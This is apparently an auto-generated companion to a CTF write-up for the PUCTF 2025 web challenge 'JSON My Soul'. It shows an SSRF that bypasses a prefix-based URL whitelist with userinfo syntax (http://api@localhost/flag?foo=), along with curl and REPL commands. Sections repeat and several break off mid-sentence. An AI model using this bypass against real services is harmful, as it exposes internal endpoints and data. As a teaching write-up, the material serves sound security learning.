# JSON My Soul

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-60787CDBCEDE114B`
> Repository: siunam321/CTF-Writeups
> Original path: PUCTF-2025/web/JSON-My-Soul/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/PUCTF-2025/web/JSON-My-Soul/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** PUCTF 2025
**Difficulty:** 

## Description

Author: @siunam 38 solves / 115 points Intended difficulty: Easy

## Concept

Author: @siunam 38 solves / 115 points Intended difficulty: Easy

## Objective

Reproduce the documented solution for JSON My Soul and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- SSRF as a Service
- SSRF as a Service (command 2)
- Exploitation

## Tools

burpsuite, curl, python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, it seems like this web application is a simple weather application. Let's try to click the "Get Latest Weather Information" button! Burp Suite HTTP history: When we clicked that button, it'll send a GET request to /api/weather with parameter url. After that, the server responds us with a JSON object. Hmm... Let's try to read this web application to have a better understanding in it. In this challenge, we can download a file: After reading the source code a little bit, we kno

```bash
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/JSON-My-Soul)-[2025.04.29|14:35:53(HKT)]
└> file JSON-My-Soul.tar.gz
JSON-My-Soul.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 20480
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/JSON-My-Soul)-[2025.04.29|14:35:53(HKT)]
└> tar -v --extract --file JSON-My-Soul.tar.gz
./
./api/
./api/src/
./api/src/app.py
./api/Dockerfile
./docker-compose.yml
./frontend/
./frontend/src/
./frontend/src/app.py
./frontend/src/templates/
./frontend/src/templates/index.html
./frontend/src/static/
./frontend/src/static/css/
./frontend/src/static/css/main.css
./frontend/Dockerfile
```

**Expected:** FLAG = os.environ.get('FLAG', '<REDACTED_FLAG>')
[...]
LOCALHOST_IP_ADDRESS = '127.0.0.1'
[...]
@app.route('/flag', methods=['GET'])
def getFlag():
    isClientAddressLocalhost = True if request.remote_addr == LOCALHOST_IP_ADDRESS else False
    if not isClientAddressLocalhost:
        return jsonify({'message': 'Try harder :D'})
    
    return jsonify({'message': FLAG})
...
WHITELIST_API_URL = os.environ.get('WHITELIST_API_URL', 'http://api')

API_ENDPOINT = '/api/weather'
[...]
@app.route(API_ENDPOINT, methods=['GET'])
def getWeatherInformation():
    url = request.args.get('url', WHITELIST_API_URL).lower().strip()
    [...]
    try:
        apiResponse = requests.get(f'{url}{API_ENDPOINT}', allow_redirects=False)
        apiJsonData = apiResponse.json()
    except:
        return jsonify({'message': 'Something went wrong with the API service. Sorry!'})

    return apiJsonData
...
WHITELIST_API_URL = os.environ.get('WHITELIST_API_URL', 'http://api')
[...]
@app.route(API_ENDPOINT, methods=['GET'])
def getWeatherInformation():
    [...]
    if not url.startswith(WHITELIST_API_URL):
        return jsonify({'message': 'Invalid API URL.'})
    [...]
...
┌[siunam♥Merc

### analysis: SSRF as a Service

In the whitelisted API URL, it's missing a forward slash (/) character at the end, which means we can make the api domain as a user information subcomponent (RFC 3986 3.2.1. User Information) and make the URL's host (domain) as localhost to perform SSRF (Server-Side Request Forgery) attack. SSRF vulnerability refers to a flaw that allows attackers to access internal services. But hang on, which port should we access? If we take a look at frontend/Dockerfile, we can see that this Flask web applic

Documented artifact:
GET /api/weather?url=http://api@localhost/flag HTTP/1.1
Host: chal.polyuctf.com:41342

**Expected:** [...]
CMD ["gunicorn", "-w", "4", "app:app", "-b 0.0.0.0:80"]
...
API_ENDPOINT = '/api/weather'
[...]
@app.route(API_ENDPOINT, methods=['GET'])
def getWeatherInformation():
    url = request.args.get('url', WHITELIST_API_URL).lower().strip()
    [...]
    try:
        apiResponse = requests.get(f'{url}{API_ENDPOINT}', allow_redirects=False)
        apiJsonData = apiResponse.json()
    except:
        return jsonify({'message': 'Something went wrong with the API service. Sorry!'})
    [...]
...
http://api@localhost/flag#

### analysis: SSRF as a Service (command 2)

In the whitelisted API URL, it's missing a forward slash (/) character at the end, which means we can make the api domain as a user information subcomponent (RFC 3986 3.2.1. User Information) and make the URL's host (domain) as localhost to perform SSRF (Server-Side Request Forgery) attack. SSRF vulnerability refers to a flaw that allows attackers to access internal services. But hang on, which port should we access? If we take a look at frontend/Dockerfile, we can see that this Flask web applic

Documented artifact:
http://api@localhost/flag?foo=

**Expected:** [...]
CMD ["gunicorn", "-w", "4", "app:app", "-b 0.0.0.0:80"]
...
API_ENDPOINT = '/api/weather'
[...]
@app.route(API_ENDPOINT, methods=['GET'])
def getWeatherInformation():
    url = request.args.get('url', WHITELIST_API_URL).lower().strip()
    [...]
    try:
        apiResponse = requests.get(f'{url}{API_ENDPOINT}', allow_redirects=False)
        apiJsonData = apiResponse.json()
    except:
        return jsonify({'message': 'Something went wrong with the API service. Sorry!'})
    [...]
...
http://api@localhost/flag#

### exploitation: Exploitation

Armed with above information, we can send the following GET request to get the flag: Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/JSON-My-Soul)-[2025.04.29|15:03:19(HKT)]
└> curl -s --get http://chal.polyuctf.com:41342/api/weather --data 'url=http://api@localhost/flag?foo=' | jq -r '.["message"]'
<REDACTED_FLAG>
```

### analysis: Why I Made This Challenge

Originally, this challenge is something related to parser differential between JSON and XML, or how clean code can lead to vulnerability (Inspired from this LiveOverflow video: Authentication Bypass Using Root Array). I even named this challenge title: "JSON My Soul", which is a reference to one of many Hololive's memes, JDON My Soul. However, during my free time, I came across with this video from freeCodeCamp.org: JavaScript Security Vulnerabilities Tutorial – With Code Examples. In Brandon's

```javascript
const allowedURLs = ["https://internal.myapp.com/data/countries.json", "https://internal.myapp.com/data/states.json"]
const url = req.query.url;

if (!allowedURLs.includes(url)) {
    return res.status(400).json({ error: "Bad URL" });
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/JSON-My-Soul)-[2025.04.29|15:17:43(HKT)]
└> nodejs
[...]
> const allowedURLs = ["https://internal.myapp.com/data/countries.json", "https://internal.myapp.com/data/states.json"]
[...]
> allowedURLs.includes("http://localhost/?foo=https://internal.myapp.com/data/countries.json");
false
...
> allowedURLs[0] = "https://internal.myapp.com";
[...]
> allowedURLs[0].startsWith("https://internal.myapp.com");
true
> allowedURLs[0].startsWith("https://internal.myapp.com@localhost/");
false
...
> const userInput = "https://internal.myapp.com@localhost";
[...]
> userInput.startsWith(allowedURLs[0]);
true

### analysis: Why I Made This Challenge (command 2)

Originally, this challenge is something related to parser differential between JSON and XML, or how clean code can lead to vulnerability (Inspired from this LiveOverflow video: Authentication Bypass Using Root Array). I even named this challenge title: "JSON My Soul", which is a reference to one of many Hololive's memes, JDON My Soul. However, during my free time, I came across with this video from freeCodeCamp.org: JavaScript Security Vulnerabilities Tutorial – With Code Examples. In Brandon's

```javascript
> allowedURLs[0].startsWith("https://internal.myapp.com/data/countries.json");
true
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/JSON-My-Soul)-[2025.04.29|15:17:43(HKT)]
└> nodejs
[...]
> const allowedURLs = ["https://internal.myapp.com/data/countries.json", "https://internal.myapp.com/data/states.json"]
[...]
> allowedURLs.includes("http://localhost/?foo=https://internal.myapp.com/data/countries.json");
false
...
> allowedURLs[0] = "https://internal.myapp.com";
[...]
> allowedURLs[0].startsWith("https://internal.myapp.com");
true
> allowedURLs[0].startsWith("https://internal.myapp.com@localhost/");
false
...
> const userInput = "https://internal.myapp.com@localhost";
[...]
> userInput.startsWith(allowedURLs[0]);
true

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `PUCTF-2025/web/JSON-My-Soul/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/PUCTF-2025/web/JSON-My-Soul/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
